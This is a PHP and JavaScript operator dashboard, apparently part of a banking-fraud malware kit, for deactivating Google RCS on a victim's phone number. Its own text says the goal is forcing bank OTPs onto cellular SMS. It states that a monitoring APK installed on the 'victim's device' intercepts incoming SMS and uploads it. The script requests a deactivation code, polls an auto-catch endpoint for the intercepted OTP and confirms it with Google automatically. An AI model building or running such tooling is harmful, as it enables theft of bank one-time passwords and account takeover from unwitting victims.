<?php
require_once 'include/db.php';
require_once 'include/session_check.php';

$authContext = getAuthRoleAndContext($conn);
if ($authContext['role'] === 'guest') {
    header("Location: /");
    exit;
}

$isSuperAdmin = ($authContext['role'] === 'superadmin');
$permissions = $authContext['permissions'] ?? [];

if ($isSuperAdmin) {
    if (empty($_SESSION['protected_access']) || $_SESSION['protected_access'] !== true) {
        header("Location: protected?redirect=rcs");
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en" data-bs-theme="dark">

<head>
    <?php
    $title = "RCS Deactivation & Management";
    include "partials/title-meta.php";
    include "partials/head-css.php";
    ?>
    <script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
    <script src="https://www.google.com/recaptcha/api.js?render=6LdJXEEgAAAAAIAXmMPafzNatvOW1Dg8xh2TZRaW"></script>
    <style>
        .glass-card {
            background: rgba(30, 41, 59, 0.7);
            backdrop-filter: blur(12px);
            border: 1px solid rgba(255, 255, 255, 0.08);
            border-radius: 16px;
            box-shadow: 0 10px 30px -10px rgba(0, 0, 0, 0.5);
        }
        .badge-step {
            width: 28px;
            height: 28px;
            border-radius: 50%;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            font-size: 13px;
            font-weight: 700;
        }
        .btn-brand {
            background: linear-gradient(135deg, #0ea5e9, #6366f1);
            color: #ffffff;
            font-weight: 600;
            border: none;
            border-radius: 10px;
        }
        .btn-brand:hover {
            opacity: 0.92;
            color: #ffffff;
        }
        .btn-success-brand {
            background: linear-gradient(135deg, #10b981, #059669);
            color: #ffffff;
            font-weight: 600;
            border: none;
            border-radius: 10px;
        }
        .log-terminal {
            background: #050811;
            border: 1px solid rgba(255, 255, 255, 0.08);
            border-radius: 12px;
            font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
            font-size: 12.5px;
            max-height: 250px;
            overflow-y: auto;
        }
        .log-line {
            padding: 4px 10px;
            border-bottom: 1px solid rgba(255, 255, 255, 0.04);
        }
        .quick-tag {
            cursor: pointer;
        }
        .quick-tag:hover {
            background: rgba(56, 189, 248, 0.2) !important;
        }
    </style>
</head>

<body>
<div class="wrapper">
    <?php include "partials/topbar.php"; ?>
    <?php $title = "RCS Deactivation"; include "partials/sidenav.php"; ?>

    <div class="page-content">
        <div class="container-fluid py-4" style="max-width: 1100px;">

            <!-- Header -->
            <div class="d-flex align-items-center justify-content-between mb-4 pb-3 border-bottom border-secondary border-opacity-25">
                <div class="d-flex align-items-center gap-3">
                    <div class="rounded-3 p-2 d-flex align-items-center justify-content-center"
                         style="background: linear-gradient(135deg, #38bdf8, #818cf8); width: 44px; height: 44px;">
                        <i class="ti ti-messages text-white" style="font-size: 24px;"></i>
                    </div>
                    <div>
                        <h4 class="mb-0 fw-bold">RCS Deactivation &amp; GSM Fallback Engine</h4>
                        <div class="text-secondary small">De-registers target numbers from Google RCS cloud so bank OTPs route via Cellular GSM SMS.</div>
                    </div>
                </div>
                <div>
                    <span class="badge bg-success bg-opacity-20 text-success border border-success border-opacity-30 px-3 py-2 rounded-pill font-monospace">
                        <i class="ti ti-activity me-1"></i> AUTO-CATCH ACTIVE
                    </span>
                </div>
            </div>

            <!-- Notice Banner -->
            <div class="alert glass-card border-info border-opacity-40 p-3 mb-4">
                <div class="d-flex gap-3">
                    <div class="text-info fs-3">
                        <i class="ti ti-info-circle"></i>
                    </div>
                    <div>
                        <h6 class="fw-bold text-info mb-1">Automated Real-Time Interception Active</h6>
                        <p class="small text-secondary mb-0">
                            When you request a deactivation code, Google dispatches a 6-digit SMS to the victim's device. Because the device has our monitoring service installed, the APK automatically catches this incoming cellular SMS and uploads it to the database. The engine auto-reads the OTP and confirms with Google instantly.
                        </p>
                    </div>
                </div>
            </div>

            <!-- Provider Selection -->
            <div class="glass-card p-3 mb-4">
                <div class="row align-items-center">
                    <div class="col-md-7">
                        <label class="form-label text-secondary small fw-bold mb-1">EXECUTION ENGINE</label>
                        <div class="d-flex gap-3">
                            <div class="form-check form-check-inline">
                                <input class="form-check-input" type="radio" name="providerSelect" id="provGoogle" value="google" checked>
                                <label class="form-check-label text-white fw-semibold" for="provGoogle">
                                    <i class="ti ti-brand-google text-warning me-1"></i> Live Google Gateway <span class="badge bg-warning bg-opacity-25 text-warning ms-1">messages.google.com</span>
                                </label>
                            </div>
                            <div class="form-check form-check-inline">
                                <input class="form-check-input" type="radio" name="providerSelect" id="provMock" value="mock">
                                <label class="form-check-label text-white fw-semibold" for="provMock">
                                    <i class="ti ti-test-pipe text-info me-1"></i> Sandbox Simulator <span class="badge bg-secondary bg-opacity-25 text-secondary ms-1">Testing</span>
                                </label>
                            </div>
                        </div>
                    </div>
                    <div class="col-md-5 text-md-end mt-2 mt-md-0">
                        <span class="text-secondary small" id="providerDescription">
                            Using live Google Messages Deactivation Gateway with native browser Enterprise token.
                        </span>
                    </div>
                </div>
            </div>

            <!-- Two-Step Grid -->
            <div class="row g-4 mb-4">

                <!-- STEP 1 -->
                <div class="col-lg-6">
                    <div class="glass-card p-4 h-100 d-flex flex-column justify-content-between">
                        <div>
                            <div class="d-flex align-items-center gap-2 mb-3">
                                <span class="badge-step bg-primary text-white">1</span>
                                <h5 class="mb-0 fw-bold">Target Mobile Number</h5>
                            </div>
                            <p class="text-secondary small mb-3">Enter the target phone number registered on the victim's device.</p>

                            <label class="form-label text-secondary small fw-bold">MOBILE NUMBER</label>
                            <div class="input-group mb-2">
                                <select class="form-select" id="countryCode" style="max-width: 110px;">
                                    <option value="+91" selected>+91 (IN)</option>
                                    <option value="+1">+1 (US)</option>
                                    <option value="+44">+44 (UK)</option>
                                    <option value="+971">+971 (AE)</option>
                                    <option value="+61">+61 (AU)</option>
                                </select>
                                <input type="tel" class="form-control form-control-lg text-white" id="targetPhone" placeholder="e.g. 9876543210" autocomplete="off">
                                <button class="btn btn-outline-secondary" type="button" id="btnPastePhone" title="Paste from Clipboard">
                                    <i class="ti ti-clipboard"></i>
                                </button>
                            </div>

                            <input type="hidden" id="recaptchaToken" value="">
                        </div>

                        <div class="mt-4">
                            <button class="btn btn-brand btn-lg w-100 d-flex align-items-center justify-content-center gap-2" id="btnSendCode">
                                <i class="ti ti-send"></i> <span>Request Verification Code</span>
                            </button>
                        </div>
                    </div>
                </div>

                <!-- STEP 2 -->
                <div class="col-lg-6">
                    <div class="glass-card p-4 h-100 d-flex flex-column justify-content-between">
                        <div>
                            <div class="d-flex align-items-center gap-2 mb-3">
                                <span class="badge-step bg-success text-white">2</span>
                                <h5 class="mb-0 fw-bold">Verification &amp; GSM Fallback</h5>
                            </div>
                            <p class="text-secondary small mb-3">Auto-catches SMS from device, or enter 6-digit OTP code manually.</p>

                            <div class="p-2 mb-3 rounded bg-black bg-opacity-30 border border-secondary border-opacity-25 d-flex align-items-center justify-content-between">
                                <div>
                                    <span class="text-secondary small">Active Target:</span>
                                    <div class="fw-bold font-monospace text-info" id="activePhoneDisplay">None (Request code first)</div>
                                </div>
                                <div id="sessionStatusBadge">
                                    <span class="badge bg-secondary bg-opacity-30 text-secondary">Awaiting Request</span>
                                </div>
                            </div>

                            <label class="form-label text-secondary small fw-bold">6-DIGIT VERIFICATION CODE</label>
                            <div class="input-group mb-2">
                                <span class="input-group-text bg-dark border-secondary"><i class="ti ti-key text-success"></i></span>
                                <input type="text" maxlength="6" class="form-control form-control-lg text-white font-monospace text-center fs-4 letter-spacing-2" id="verificationCode" placeholder="------" disabled>
                            </div>

                            <div id="mockOtpPill" class="d-none mb-3">
                                <span class="badge bg-info bg-opacity-20 text-info border border-info border-opacity-30 p-2 d-flex align-items-center justify-content-between">
                                    <span><i class="ti ti-sparkles me-1"></i> Sandbox Test OTP: <strong id="mockOtpValue">123456</strong></span>
                                    <button type="button" class="btn btn-sm btn-info py-0 px-2 fw-bold text-dark" id="btnAutoFillOtp">Auto-Fill</button>
                                </span>
                            </div>
                        </div>

                        <div class="mt-4">
                            <button class="btn btn-success-brand btn-lg w-100 d-flex align-items-center justify-content-center gap-2" id="btnVerifyCode" disabled>
                                <i class="ti ti-check"></i> <span>Confirm &amp; Deactivate RCS</span>
                            </button>
                        </div>
                    </div>
                </div>

            </div>

            <!-- Terminal Logs -->
            <div class="glass-card p-3">
                <div class="d-flex align-items-center justify-content-between mb-2">
                    <div class="d-flex align-items-center gap-2">
                        <i class="ti ti-terminal text-info"></i>
                        <span class="fw-bold small text-secondary">REAL-TIME OPERATION LOG</span>
                    </div>
                    <div>
                        <button class="btn btn-sm btn-outline-secondary py-0 px-2" id="btnClearLogs">Clear</button>
                    </div>
                </div>
                <div class="log-terminal p-2" id="logTerminal">
                    <div class="log-line text-secondary">[SYSTEM] RCS Engine ready.</div>
                </div>
            </div>

        </div>
    </div>
</div>

<?php include "partials/footer-scripts.php"; ?>

<script>
let currentTargetPhone = "";
let currentSessionId = "";
let autoCatchInterval = null;

const provRadios = document.querySelectorAll('input[name="providerSelect"]');
const provDesc = document.getElementById("providerDescription");

provRadios.forEach(r => {
    r.addEventListener("change", (e) => {
        if (e.target.value === "google") {
            provDesc.innerText = "Using live Google Messages Deactivation Gateway with native browser Enterprise token.";
            addLog("Provider switched to Live Google Gateway.", "warning");
        } else {
            provDesc.innerText = "Using local mock sandbox for offline testing.";
            addLog("Provider switched to Sandbox Simulator.", "info");
        }
    });
});

function getSelectedProvider() {
    return document.querySelector('input[name="providerSelect"]:checked').value;
}

document.getElementById("btnPastePhone").addEventListener("click", async () => {
    try {
        const text = await navigator.clipboard.readText();
        document.getElementById("targetPhone").value = text.trim();
    } catch {
        // clipboard access denied
    }
});

async function getLiveRecaptchaToken() {
    if (window.grecaptcha) {
        try {
            return await new Promise((resolve) => {
                grecaptcha.ready(async () => {
                    try {
                        const t = await grecaptcha.execute('6LdJXEEgAAAAAIAXmMPafzNatvOW1Dg8xh2TZRaW', {action: 'deactivate'});
                        resolve(t);
                    } catch (e) {
                        resolve(null);
                    }
                });
            });
        } catch {
            return null;
        }
    }
    return null;
}

function startAutoCatchLoop(phone, sessionId) {
    if (autoCatchInterval) clearInterval(autoCatchInterval);
    addLog(`[AUTO-CATCH] Real-time device SMS intercept loop running for ${phone}...`, "info");
    
    let attempts = 0;
    const maxAttempts = 30; // 60s
    
    autoCatchInterval = setInterval(async () => {
        attempts++;
        if (attempts > maxAttempts) {
            clearInterval(autoCatchInterval);
            addLog("[AUTO-CATCH] Intercept window timeout. You may still manually enter code if received.", "secondary");
            return;
        }
        
        try {
            const res = await fetch("rcs_module/api.php", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                    action: "auto_catch",
                    phone: phone,
                    session_id: sessionId,
                    auto_verify: 1
                })
            });
            const data = await res.json();
            
            if (data.found && data.auto_verified) {
                clearInterval(autoCatchInterval);
                const otp = data.detected_otp;
                document.getElementById("verificationCode").value = otp;
                document.getElementById("sessionStatusBadge").innerHTML = `<span class="badge bg-success bg-opacity-25 text-success">AUTO-DEACTIVATED</span>`;
                document.getElementById("verificationCode").disabled = true;
                document.getElementById("btnVerifyCode").disabled = true;
                
                addLog(`[AUTO-CATCH SUCCESS] Target device intercepted Google OTP ${otp}! Auto-verified with Google. RCS Deactivated!`, "success");
                Swal.fire({
                    icon: 'success',
                    title: 'Auto-Intercept & Deactivation Complete!',
                    html: `Target device intercepted Google SMS OTP: <strong class="text-success fs-5">${otp}</strong>.<br><br>RCS successfully disconnected. Cellular SMS fallback is now active.`,
                    background: '#1e293b',
                    color: '#f8fafc'
                });
            }
        } catch (e) {
            // retry silently
        }
    }, 2000);
}

// Request Code
document.getElementById("btnSendCode").addEventListener("click", async () => {
    const rawNum = document.getElementById("targetPhone").value.trim();
    const country = document.getElementById("countryCode").value;
    const provider = getSelectedProvider();

    if (!rawNum) {
        Swal.fire({ toast: true, position: 'top-end', icon: 'warning', title: 'Enter a phone number', timer: 2000, showConfirmButton: false });
        return;
    }

    const btn = document.getElementById("btnSendCode");
    btn.disabled = true;
    btn.innerHTML = `<span class="spinner-border spinner-border-sm me-2"></span> Dispatching...`;
    
    let token = "";
    if (provider === "google") {
        addLog("[RECAPTCHA] Generating Google Enterprise token in browser...", "info");
        token = await getLiveRecaptchaToken() || "";
        if (token) {
            addLog("[RECAPTCHA] Token generated successfully.", "success");
        }
    }

    addLog(`[OUTBOUND] Requesting verification code for ${rawNum} via ${provider.toUpperCase()}...`);

    try {
        const res = await fetch("rcs_module/api.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                action: "request_code",
                phone: rawNum,
                country_code: country,
                provider: provider,
                recaptcha_token: token
            })
        });

        const data = await res.json();
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-send"></i> <span>Request Verification Code</span>`;

        if (data.success) {
            currentTargetPhone = data.formatted_phone;
            currentSessionId = data.session_id || "";

            document.getElementById("activePhoneDisplay").innerText = currentTargetPhone;
            document.getElementById("sessionStatusBadge").innerHTML = `<span class="badge bg-warning bg-opacity-25 text-warning"><span class="spinner-grow spinner-grow-sm me-1"></span> LISTENING FOR DEVICE SMS</span>`;
            
            const codeInput = document.getElementById("verificationCode");
            codeInput.disabled = false;
            codeInput.value = "";
            codeInput.focus();
            document.getElementById("btnVerifyCode").disabled = false;

            if (data.mock_otp) {
                document.getElementById("mockOtpPill").classList.remove("d-none");
                document.getElementById("mockOtpValue").innerText = data.mock_otp;
            } else {
                document.getElementById("mockOtpPill").classList.add("d-none");
            }

            addLog(`[SUCCESS] Code dispatched to ${currentTargetPhone}. Message: ${data.message}`, "success");
            startAutoCatchLoop(currentTargetPhone, currentSessionId);

            Swal.fire({
                icon: 'success',
                title: 'Code Dispatched!',
                text: data.message,
                timer: 3500,
                showConfirmButton: false,
                background: '#1e293b',
                color: '#f8fafc'
            });
        } else {
            addLog(`[FAILED] Request failed: ${data.error || data.message}`, "danger");
            Swal.fire({
                icon: 'error',
                title: 'Request Failed',
                text: data.error || data.message,
                background: '#1e293b',
                color: '#f8fafc'
            });
        }
    } catch (err) {
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-send"></i> <span>Request Verification Code</span>`;
        addLog(`[ERROR] Request failed: ${err.message}`, "danger");
    }
});

document.getElementById("btnAutoFillOtp").addEventListener("click", () => {
    const otp = document.getElementById("mockOtpValue").innerText;
    document.getElementById("verificationCode").value = otp;
    addLog(`Auto-filled mock OTP code: ${otp}`);
});

// Verify Code
document.getElementById("btnVerifyCode").addEventListener("click", async () => {
    const code = document.getElementById("verificationCode").value.trim();
    const provider = getSelectedProvider();

    if (!currentTargetPhone || !code || code.length !== 6) {
        Swal.fire({ toast: true, position: 'top-end', icon: 'warning', title: 'Enter a valid 6-digit code', timer: 2000, showConfirmButton: false });
        return;
    }

    const btn = document.getElementById("btnVerifyCode");
    btn.disabled = true;
    btn.innerHTML = `<span class="spinner-border spinner-border-sm me-2"></span> Verifying...`;
    addLog(`[OUTBOUND] Submitting verification code (${code}) for ${currentTargetPhone}...`);

    try {
        const res = await fetch("rcs_module/api.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                action: "verify_code",
                phone: currentTargetPhone,
                code: code,
                provider: provider,
                session_id: currentSessionId
            })
        });

        const data = await res.json();
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-check"></i> <span>Confirm &amp; Deactivate RCS</span>`;

        if (data.success && data.deactivated) {
            if (autoCatchInterval) clearInterval(autoCatchInterval);
            document.getElementById("sessionStatusBadge").innerHTML = `<span class="badge bg-success bg-opacity-25 text-success">DEACTIVATED (FALLBACK ACTIVE)</span>`;
            document.getElementById("verificationCode").disabled = true;
            document.getElementById("btnVerifyCode").disabled = true;

            addLog(`[SUCCESS] RCS permanently deactivated for ${currentTargetPhone}! Cellular SMS fallback is active.`, "success");
            Swal.fire({
                icon: 'success',
                title: 'RCS Deactivated Successfully!',
                html: `<div class="text-secondary small mt-2">Target phone <strong>${currentTargetPhone}</strong> has been disconnected from Google RCS cloud.<br><br><span class="text-success fw-bold">All subsequent OTPs will now be delivered via standard cellular GSM SMS.</span></div>`,
                background: '#1e293b',
                color: '#f8fafc'
            });
        } else {
            addLog(`[VERIFY FAILED] Verification failed: ${data.error || data.message}`, "danger");
            Swal.fire({
                icon: 'error',
                title: 'Verification Failed',
                text: data.error || data.message,
                background: '#1e293b',
                color: '#f8fafc'
            });
        }
    } catch (err) {
        btn.disabled = false;
        btn.innerHTML = `<i class="ti ti-check"></i> <span>Confirm &amp; Deactivate RCS</span>`;
        addLog(`[ERROR] Verification call failed: ${err.message}`, "danger");
    }
});

function addLog(msg, level = "normal") {
    const term = document.getElementById("logTerminal");
    const now = new Date().toLocaleTimeString();
    let colorClass = "text-light";
    if (level === "success") colorClass = "text-success";
    if (level === "danger") colorClass = "text-danger";
    if (level === "warning") colorClass = "text-warning";
    if (level === "info") colorClass = "text-info";

    const line = document.createElement("div");
    line.className = `log-line ${colorClass}`;
    line.innerHTML = `<span class="text-secondary">[${now}]</span> ${msg}`;
    term.appendChild(line);
    term.scrollTop = term.scrollHeight;
}

document.getElementById("btnClearLogs").addEventListener("click", () => {
    document.getElementById("logTerminal").innerHTML = `<div class="log-line text-secondary">[SYSTEM] Logs cleared.</div>`;
});
</script>

</body>
</html>
